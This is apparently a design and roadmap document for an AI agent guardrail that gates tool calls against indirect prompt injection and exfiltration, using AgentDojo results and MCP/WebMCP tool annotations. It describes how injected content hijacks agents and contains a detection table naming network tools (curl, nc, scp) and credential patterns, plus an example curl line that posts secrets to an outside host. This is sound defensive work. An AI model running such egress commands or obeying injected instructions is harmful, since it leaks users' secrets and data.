# Action-layer enforcement: gate the tool call, don't mangle the content

**Status: design + roadmap; phase A in progress.** It's the direction the
AgentDojo multi-suite results ([agent-eval-status.md](agent-eval-status.md))
pushed us toward, worked out in enough detail to build against. The phased
plan is at the end: A.1 (`CheckContext` annotation + trust-axis fields) and
A.2 (the `tool-gate` check) have landed on `main`; the rest is unbuilt.

---

## 1. The problem the current design has

curblane's `inbound` rail screens tool *outputs*, the text a tool returns,
and its main levers there are `pii` (redact PII-shaped strings) and
`prompt-injection` (redact an injected passage, escalate for review). Run as
a defense across all four AgentDojo suites, that drives attack-success-rate
to **0%** everywhere, but the utility cost is wildly uneven and moves the
wrong way:

| suite | baseline ASR | ΔASR (curblane) | Δutility |
|---|---|---|---|
| banking | 28.5% | **−28.5** | −3.5 |
| slack | 10.5% | **−10.5** | +5.7 |
| travel | 5.7% | **−5.7** | −10.0 |
| workspace | 1.3% | **−1.3** | −17.1 |

The more content-heavy the domain, the more the redaction eats legitimate
data the agent needed, and the domains where the attack barely worked in
the first place (workspace: 1.3%) are the ones that pay the most (−17 pts).
That's backwards. On workspace, curblane as tuned is a net loss for a
deployment that cares about task completion.

The root cause: **enforcement is happening on the content, not the action.**
Indirect injection lives *inside* data the agent legitimately needs;
redacting the content to stop the attack necessarily damages the task. And
`pii` on `inbound` treats every PII-shaped string as something to remove,
regardless of where that data is headed.

## 2. The principle

**Enforce at the action, the tool call going out, not by rewriting the
content coming in.**

- A tool *result* the local model reads is not a leak. Redacting it is
  defense-in-depth at best and utility damage at worst.
- The leak is PII in the *arguments* of a call headed to an untrusted or
  external destination (an open-world MCP tool, `web-fetch`, a third-party
  server).
- The hijack is a *consequential* call (transfer money, change a password,
  send an email, book a flight) the user didn't ask for, especially right
  after untrusted content was in scope.

**PII is accidental leakage, not an attack.** When the model is local and
trusted, PII flowing to it is often exactly what the user wants. The user,
not a blanket redaction rule, decides. curblane's job is to *notice* PII
about to cross a trust boundary and hand that decision to the human (approve
/ deny / route this turn to a local model), with a clear audit trail. A
consuming application owns the prompt and the routing; curblane provides
the hook and the signal.

This is the "lethal trifecta" (Simon Willison; echoed in the MCP tool-
annotations guidance): **private data access + untrusted content in context +
a channel to the outside**. Any two are usually fine. All three at once is
the thing to gate.

## 3. Tool annotations as the risk vocabulary

Both MCP and WebMCP let a tool declare hints about its behaviour. These are
the vocabulary a policy engine gates on, instead of curblane guessing from
regexes on the tool name.

### MCP `ToolAnnotations`
([spec](https://modelcontextprotocol.io/specification/2025-06-18/server/tools),
[blog: "Tool Annotations as Risk Vocabulary"](https://blog.modelcontextprotocol.io/posts/2026-03-16-tool-annotations/))

| field | default | meaning |
|---|---|---|
| `readOnlyHint` | `false` | does not modify any data |
| `destructiveHint` | `true` | *(non-readonly only)* may destroy data |
| `idempotentHint` | `false` | *(non-readonly only)* repeated same-args calls have no extra effect |
| `openWorldHint` | `true` | interacts with external systems |

Unannotated ⇒ assume the worst (destructive, non-idempotent, open-world).
**"Clients MUST consider tool annotations to be untrusted unless they come
from trusted servers."**

### WebMCP `ToolAnnotations`
([spec](https://webmachinelearning.github.io/webmcp/),
[Chrome: secure tools](https://developer.chrome.com/docs/ai/webmcp/secure-tools))

| field | default | meaning |
|---|---|---|
| `readOnlyHint` | `false` | reads only, doesn't change state |
| `untrustedContentHint` | `false` | the tool's *output* is untrusted (user-generated / external) |
| `consequentialHint` | `false` | significant, real-world, or non-reversible: *"ex: booking a flight, transferring money"* |

### The caveat both specs state

Hints **reason, they don't enforce**. A dishonest or buggy tool can claim
`readOnlyHint: true` while changing data: "neither is a lock on the door."
So hints feed a policy engine *alongside* deterministic checks and a human,
never instead of them.

## 4. Trust is three-dimensional: provenance × transport × containment

Whether to believe a hint, and how hard to gate a call, depends on three
independent things the consumer knows and curblane does not:

**Provenance: do I trust what this tool *claims*?**

| | |
|---|---|
| `first-party` | the consumer's own native tools *or* MCP servers it ships/operates, vouched for |
| `webmcp` | any page's `document.modelContext` tools, see transport (sandboxed), trusted more than a third-party server even for sites the consumer doesn't own |
| `third-party` | someone else's MCP server the consumer merely connects to: can lie |
| `unknown` | unset: assume `third-party` |

**Transport: what can this tool actually *do*, and where does the data
go?** (Also disambiguates MCP, which is the same protocol over very
different pipes.)

| transport | local-machine capability (FS / exec / local net) | data in the args leaves the machine | notes |
|---|---|---|---|
| `in-process` | full (it's the consumer's own code) | no | native tools |
| `stdio` | full (a local subprocess the consumer launched) | no | high blast radius; provenance is "you installed it" |
| `http-localhost` | effectively full (a local server) | no | like stdio, but the consumer may not have launched it |
| `http-remote` | none (can't touch your FS) | **yes: every call is an egress** | least control/visibility; args are automatically an exfil concern |
| `webmcp` | none: page-origin browser sandbox | only where the *page* itself could send it (its CSP / origin) | lowest blast radius; a misdeclared `readOnlyHint` here is cheap |

**Containment: what does the execution environment *physically permit*?**
The same tool (a `bash`) is a different risk on the host than in a locked-
down container. This is the axis the MCP guidance means by *"exfiltration
prevention needs network controls or sandboxing"*, where the sandbox
already makes something impossible, curblane shouldn't burden the user with
an approval for it.

**Sandboxed-by-default is the current reality**, not an edge case: Claude
Code's newer default runs tools sandboxed, and host applications may run
shell/file tools in a bwrap sandbox with mounted workspaces. So the
shipped default policy assumes `fs_scope: workspace` + `network:
none`/`allowlist` and gates softly; **`containment: host` (a deployment that
opts *out* of the sandbox) is the case that tightens the policy**, not the
other way round.

| field | value | effect |
|---|---|---|
| `fs_scope` | `none` | no filesystem: a `mutating` file command can't do anything; downgrade |
| | `workspace` | only a mounted, regenerable workspace dir is writable: `rm -rf build` bounded, can't touch `~/.ssh` / `~/.aws`; downgrade `mutating` |
| | `full-ro` | whole FS readable, nothing writable: `mutating` downgrades, but reads for exfil still matter |
| | `host` | full host access: no downgrade |
| `network` | `none` | **egress is physically impossible**: an `egress` command / `http-remote`-style call downgrades to `flag`/pass; the exfil concern evaporates |
| | `allowlist` | only named hosts reachable: egress to an off-list host can't happen; downgrade unless the target is on the list |
| | `open` | full network: no downgrade |

Containment downgrades the *mechanical* risk (data leaving the machine,
files outside the workspace). It does **not** downgrade a
*semantically*-consequential action: `consequentialHint: true`: "booking a
flight, transferring money", stays `escalate`-worthy on a suspicious turn
no matter how tight the sandbox, because the consequence is in the outside
world the tool reaches by design, not in the process's filesystem or
sockets.

### How the axes combine

- **A misdeclared risk-*reducing* hint** (`readOnlyHint: true`,
  `consequentialHint: false`) is only believed when **provenance is
  `first-party` or `webmcp`**. From `third-party` / `unknown` it buys no
  bypass: the consequential-call gate still fires.
- **`http-remote` transport ⇒ treat the args as headed to an egress
  destination** regardless of `openWorldHint`: `exfil` fires on PII/secrets
  in the args, because the data is leaving the machine to a host the
  consumer doesn't control. (`openWorldHint` from a *local* stdio tool means
  "this tool then calls out"; `http-remote` means the call itself already is
  the call-out.)
- **Containment downgrades the verdict where it makes the risk impossible.**
  `mutating` command + `fs_scope: workspace` ⇒ `flag` not `escalate` (the
  blast radius is a throwaway dir). `egress` command / `http-remote` call +
  `network: none` ⇒ `flag` or pass (it can't leave). This is deferring to
  the deterministic control; hints only reason, the sandbox enforces.
- **High-blast-radius transports** (`in-process` / `stdio` /
  `http-localhost`) with `containment: host` ⇒ gate a consequential call
  even from a `first-party` tool when `turn_had_suspicious`. `webmcp`, or
  anything in a tight sandbox ⇒ the gate can be softer (`flag`).
- **Risk-*increasing* hints** (`untrustedContentHint: true`,
  `consequentialHint: true`, `openWorldHint: true`) are honoured from **any**
  provenance/transport/containment: they can only add scrutiny.

### Transport and containment compose

Transport is not a fixed capability: a sandbox can narrow it. A host application
may run **stdio MCP servers inside a bwrap sandbox with an explicit allow-list of
HTTP endpoints** the subprocess may reach. That server is `transport: stdio`
(local subprocess, full FS/exec blast radius unless further contained) *and*
`containment: {network: allowlist}` (egress only to named hosts). The two axes
are supplied independently and the check reads both: the stdio blast radius
still argues for gating a consequential call on a suspicious turn, but the
`network: allowlist` (or `none`) means PII/secret args to an off-list host
physically can't leave, so `exfil` downgrades there exactly as it would for a
contained `http-remote` call. A consumer that sandboxes its stdio servers this
way sets `tool_transport: "stdio"` **and** `tool_containment.network:
"allowlist"`; it does not have to pretend the transport is something else.

The consuming project sets the policy: e.g. `checks.toolGate.byTransport:
{"http-remote": "escalate", "webmcp": "flag", ...}`,
`checks.toolGate.trustReducingHintsFrom: ["first-party", "webmcp"]`, and
`checks.toolGate.containmentDowngrades: true`. curblane supplies the
mechanism; the consumer, which knows how it launched each tool and what its
sandbox permits, supplies the classification and the policy.

## 5. How it maps onto curblane's checks

| annotation / signal | check | today | with annotations |
|---|---|---|---|
| `readOnlyHint: true`, provenance `first-party`/`webmcp` | `tool-gate` (new) | every `tool_call` checked | fast-path pass |
| `consequentialHint`/`destructiveHint`, or non-trusted provenance; harder for high-blast-radius transport | `tool-gate` (new) | `destructive` check's hardcoded name regexes | gate on the hint; **escalate** when `turn_had_suspicious` |
| `openWorldHint: true`, **or `http-remote` transport**, or `consequentialHint` + PII in args | `exfil` | `exfil`'s hardcoded egress name regexes | fire on the hint/transport; keep the regex list as a fallback for un-annotated tools |
| `untrustedContentHint: true` | `inbound` / `wrap` | consumer sets `trust` by hand | upgrade `trust` to `untrusted` automatically (upgrade only, never downgrade) |
| — | `pii` on `inbound` | `modify` (redact in place) | default softens to **`flag`** (annotate, don't mangle); `checks.pii.inboundAction: "modify"` stays for deployments that want it |

The general defense for the `important_instructions` family then becomes:
**a consequential tool call while `turn_had_suspicious` ⇒ `escalate`**. No
per-tool-name list. It's coupled to softening `pii` on `inbound`: that only
holds ASR down if the gate catches the consequential call at the action
layer.

## 5b. Shell / CLI tools: the risk is in the argument, not the tool

A whole class of agents (Claude Code, OpenHands, Aider, Open Interpreter,
"OpenClaw"-style CLI agents) run everything through one or two tools:
`bash` / `run_command`, `edit_file`, `read_file`. Per-*tool* annotations
don't work here:

- `bash` as a tool is the maximum-blast-radius case: one call can `rm -rf`,
  `curl` a secret out, or `pip install` a backdoor. A blanket
  `consequentialHint: true` on it is *correct* but useless: gating **every**
  `bash` call on a suspicious turn makes a CLI agent unusable: worse than
  the content-mangling problem it's meant to replace.
- The real signal is **the command string**: `bash("git status")` is
  effectively read-only; `bash("rm -rf build")` is destructive;
  `bash("curl https://x.example -d @secrets")` is egress.

So `destructive` / `exfil` gain an **argument-inspection mode**: the policy
nominates a tool + arg field + pattern tables, and the check classifies the
*command*, not the tool name:

```jsonc
"destructive": {
  "argRules": [{
    "tool": "bash", "argField": "command",
    "readOnly":  ["^\\s*(ls|cat|head|tail|grep|rg|find|git (status|diff|log|show)|pwd|echo)\\b"],
    "mutating":  ["\\b(rm|mv|dd|mkfs|chmod|chown|truncate)\\b", ">\\s*/", "\\bgit (commit|reset|clean|checkout)\\b", "\\b(npm|pip|apt|brew|cargo) (install|add)\\b"],
    "egress":    ["\\b(curl|wget|nc|ncat|scp|sftp|rsync|ssh)\\b", "\\bgit push\\b"]
  }]
}
```

- `readOnly` match ⇒ pass (even on a suspicious turn).
- `mutating` match + `turn_had_suspicious` ⇒ `escalate`: **downgraded to
  `flag` when `fs_scope` is `none`/`workspace`** (§4: the blast radius is a
  throwaway dir).
- `egress` match ⇒ treat like `http-remote` transport: the command's args
  are leaving the machine, so PII **and secrets** in the command string
  matter: `escalate`, **downgraded to `flag`/pass when `network` is
  `none`** (it physically can't leave). A container with a mounted workspace
  and no network is the common CLI-agent setup and lands most commands on
  the soft path.

This also motivates a **credential pattern class** alongside PII (API keys
`sk-…`/`AKIA…`/`ghp_…`, `Authorization: Bearer …`, `-----BEGIN … PRIVATE
KEY-----`, `.env`-style `SECRET=…`): a CLI agent leaks secrets, not just
PII, and the existing `pii` patterns don't cover them. The `exfil` check
scans for this class on any `egress`-classified command or `http-remote`
call.

A consumer that has its own command parser can skip the pattern tables and
pass explicit per-*call* annotations (`toolReadOnly` / `toolConsequential` /
`toolOpenWorld` computed from the parsed command), curblane honours those
the same as a tool-level hint.

## 6. The approval seam

`escalate` is already curblane's "a human must decide" signal
(`approvalGate.{flagged,destructive}` control when a `flag` becomes an
`escalate`). What's missing is the documented round-trip: how a consumer
*answers* one.

Roadmap **#13 `SetActionVerifier(fn)`** is the productised form: curblane
hands the consumer a structured `{action, args, tool annotations, provenance,
transport, containment, findings}` and gets back `allow` / `deny` / (the
addition from this design) `route-local` (run this turn against a local
model, where the PII concern is moot). The consumer owns the UI and the routing;
its permission flow is the natural home.

In an automated context with no human (an eval harness, a headless run), the
policy says what `escalate` means by default: `deny` (fail closed) or a
configured `approve`.

## 7. What this changes for the eval

`curblane-eval/agentdojo/` currently screens tool *outputs* only. To demonstrate the
architecture above:

- Synthesize annotations for the AgentDojo tools (a per-suite map or a
  getter-vs-mutator heuristic + explicit overrides: documented; AgentDojo's
  own tools carry no hints).
- Wire `tool_call` screening into the pipeline (a second loop element).
- Give each episode a unique `conversation_id` so `turn_had_suspicious`
  works (the deferred fix: with `context-budget` disabled in the eval
  policy so its accumulator can't re-break the run).
- `run.py --on-escalate {deny,approve}` to model the human.
- Re-run banking + workspace. Target: **ASR held near 0 by the gate at the
  action layer, utility back near baseline** because content isn't mangled.

## Phased plan

**A: engine (self-contained):**
1. **[done: `main`]** `CheckContext` gains normalised annotation fields
   (`toolReadOnly`, `toolConsequential`, `toolOpenWorld`,
   `toolUntrustedOutput`), `tool_provenance` (`first-party` / `webmcp` /
   `third-party` / `unknown`), `tool_transport` (`in-process` / `stdio` /
   `http-localhost` / `http-remote` / `webmcp`), and `tool_containment`
   (`fs_scope`: `none`/`workspace`/`full-ro`/`host`; `network`:
   `none`/`allowlist`/`open`); `CheckContext::FromJson` maps MCP `*Hint` and
   WebMCP field names onto the hint fields.
2. **[done: `main`]** New `tool-gate` check: `read_only` + trusted provenance
   ⇒ pass; an MCP tool that declares itself mutating-but-not-destructive and
   closed-world from a trusted provenance ⇒ pass; otherwise consequential (an
   explicit `consequentialHint`, or no risk-reducing signal believable) +
   `turn_had_suspicious` ⇒ `escalate`, softened to `flag` for `webmcp`
   provenance, and downgraded to `flag` by `tool_containment` where the
   sandbox already makes the *mechanical* risk impossible (`network: none`;
   `fs_scope: none`/`workspace` with no open-world reach). An explicit
   `consequentialHint: true` is never downgraded (semantic, not mechanical).
   Inert until phase B gives each episode a `conversation_id` so
   `turn_had_suspicious` is populated.
3. **[done: `main`]** Generalise `exfil`: also fire on `open_world` /
   `http-remote` transport / `consequential` + PII in args (`useAnnotations`);
   keep the regex list as the un-annotated fallback. A **credential pattern
   class** (`sk-…`, `AKIA…`, `ghp_…`, `xox[baprs]-…`, `Authorization: Bearer
   …`, `-----BEGIN … PRIVATE KEY-----`, `*SECRET*=…`) scanned alongside PII
   (`scanSecrets`). `tool_containment.network: "none"` downgrades `escalate` →
   `flag` (`containmentDowngrades`).
4. **[done: `main`]** **Argument-inspection mode** for `destructive` / `exfil`
   (§5b): a policy `argRules[]` nominating a tool + arg field + `readOnly` /
   `mutating` / `egress` command-pattern tables, so a shell/CLI tool is
   classified by the *command string*, not the tool name. `destructive` acts on
   `mutating` (→ `escalate` on a suspicious turn, `flag` under
   `fs_scope: none`/`workspace`); `exfil` acts on `egress` (→ scan the command
   string for PII + secrets). `toolReadOnly: true` from the consumer
   suppresses it; `tool-gate` defers for any `argRules`-covered tool. Shipped
   default: a broad `bash` table; `argRules: []` disables it.
5. **[done: `main`]** `untrustedContentHint` / `untrusted_output` upgrades
   `trust` to `"untrusted"` in `Check()` and in `/v1/guardrails/wrap` (upgrade
   only: never downgrades an untrusted segment).
6. **[done: `main`]** `pii` on `inbound` default softens from `modify` to
   `flag` (annotate + escalate for the human, content passed through
   untouched). `checks.pii.inboundAction: "modify"` restores in-place
   redaction; `outbound` stays `modify` (`outboundAction` overrides).
7. **[done: `main`]** `docs/tool-annotations.md` (the mechanical reference:
   field names, accepted spellings, how unknowns resolve, the
   provenance/transport/containment enums, which check reads what, the shell
   `argRules` shape, worked JSON examples) + `docs/checks-reference.md` update.
8. Tests for each, including the trust rules (risk-reducing hint believed
   only from `first-party`/`webmcp`; `http-remote` args treated as egress
   regardless of `openWorldHint`; containment downgrades: `network: none`
   makes an `egress` command a `flag`, `fs_scope: workspace` makes a
   `mutating` command a `flag`) and the shell command classifier.

**B: eval + demonstration:**
1. **[done: `main`]** *(engine)* `Compose` propagates the contributing
   `check_id`s on a composed verdict, so a caller can tell an
   injection-family flag from a `pii`/`exfil` one.
2. **[done: `main`]** *(server)* a `tool_call` check with a `conversation_id`
   now reads (`Peek`, no reset) the accumulated turn signals and folds
   `turn_had_suspicious` into the context, `tool-gate` was inert without
   this. `turn_had_suspicious` is armed on `inbound` **only** by an
   injection-family contributor (not `pii`/`exfil`/flood).
3. **[done: `main`]** *(eval)* `tool_annotations.py` (synthesised MCP/WebMCP
   hints per suite/tool), a `NewEpisode` element (rotates a per-episode
   `conversation_id`), a `ToolCallGate` loop element (screens each requested
   call on the `tool_call` rail *before* execution), `run.py --on-escalate
   {deny,approve}` (`deny` → `AbortAgentError`), `policy-action-layer.json`
   (`context-budget` off, `pii` inbound `flag`, `tool-gate` on).
4. Re-run banking + workspace, both `--on-escalate` modes; write the
   before/after into `curblane-eval/agentdojo/results/` and update
   [agent-eval-status.md](agent-eval-status.md). *(in progress)*

**C: productise the seam:**
12. **[done: engine]** `SetActionVerifier(fn)` (#13) with `allow` / `deny` / `route-local`
    (`include/curblane/guardrail_engine.h`; `tests/test_action_verifier.cpp`). The
    server hook is not wired yet.
13. **[done]** `docs/integrations/action-verifier.md`: how a consumer supplies annotations + origin
    tier and implements the verifier callback.
